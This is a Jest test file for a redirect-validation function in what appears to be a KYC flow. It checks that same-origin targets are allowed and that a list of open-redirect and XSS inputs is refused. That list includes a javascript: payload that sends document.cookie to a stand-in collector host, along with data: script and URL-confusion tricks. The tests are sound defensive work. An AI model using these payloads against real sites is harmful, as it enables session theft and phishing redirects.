/// <reference types="jest" />

import { safeKycRedirect } from '@/lib/utils/kyc/safeRedirect';

const APP = 'https://app.example.test';

describe('safeKycRedirect', () => {
  it('follows an address on the app itself', () => {
    expect(safeKycRedirect(`${APP}/card/activate?step=2`, [APP])).toBe(
      `${APP}/card/activate?step=2`,
    );
  });

  it('reads a path against the app', () => {
    expect(safeKycRedirect('/deposit', [APP])).toBe(`${APP}/deposit`);
  });

  it('follows the configured base address as well as the current origin', () => {
    expect(safeKycRedirect('https://base.example.test/x', [APP, 'https://base.example.test'])).toBe(
      'https://base.example.test/x',
    );
  });

  it.each([
    ["javascript:fetch('https://collector.example.test/?d='+document.cookie)"],
    ['JavaScript:alert(1)'],
    [' javascript:alert(1)'],
    ['java\tscript:alert(1)'],
    ['data:text/html,<script>alert(1)</script>'],
    ['vbscript:msgbox(1)'],
    ['blob:https://app.example.test/1234'],
    ['https://other.example.test/'],
    ['//other.example.test/path'],
    ['/\\other.example.test/path'],
    ['https://app.example.test@other.example.test/'],
    ['https://user:pass@app.example.test/'],
    ['https://app.example.test.other.example.test/'],
    ['http://app.example.test/'],
  ])('refuses %s', target => {
    expect(safeKycRedirect(target, [APP])).toBeUndefined();
  });

  it('refuses everything when there is nothing to compare with', () => {
    expect(safeKycRedirect('/deposit', [])).toBeUndefined();
    expect(safeKycRedirect('/deposit', ['', undefined, 'not an address'])).toBeUndefined();
    expect(safeKycRedirect(undefined, [APP])).toBeUndefined();
    expect(safeKycRedirect('', [APP])).toBeUndefined();
  });
});
